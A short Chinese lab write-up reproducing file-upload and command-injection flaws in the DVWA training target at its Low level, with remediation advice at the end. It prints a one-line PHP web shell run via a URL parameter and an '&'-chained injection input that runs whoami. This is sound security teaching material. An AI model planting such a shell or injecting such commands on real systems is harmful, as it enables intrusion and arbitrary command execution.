# 文件上传 + 命令注入复现（DVWA-Low）
## 1. 漏洞原理
- 文件上传：服务端未校验文件后缀与类型，直接保存至Web目录，导致恶意脚本被解析执行
- 命令注入：服务端将用户输入直接拼入系统命令，未过滤管道符/逻辑符，导致额外命令被执行
## 2. 测试环境
- 靶场：DVWA (Security Level: Low)
- 工具：Chrome浏览器
## 3. 复现步骤
### 文件上传
1. 构造 `shell.php` 内容：`<?php system($_GET['cmd']); ?>`
2. 上传至File Upload模块
3. 访问 `http://127.0.0.1/dvwa/hackable/uploads/shell.php?cmd=id`，返回系统UID/GID
![选择文件](img/upload_select.png)
![命令执行](img/upload_exec.png)
### 命令注入
1. 进入Command Injection模块
2. 输入框提交：`127.0.0.1 & whoami`
3. `&` 符号绕过单命令限制，成功回显当前执行用户
![拼接执行](img/cmd_inject.png)
## 4. 修复建议
- 上传：白名单校验后缀+MIME类型，文件重命名，存放于非Web可访问目录，禁止解析执行
- 注入：使用参数化命令执行（如 `escapeshellarg()`），严格过滤 `& | ; $ ` 等特殊字符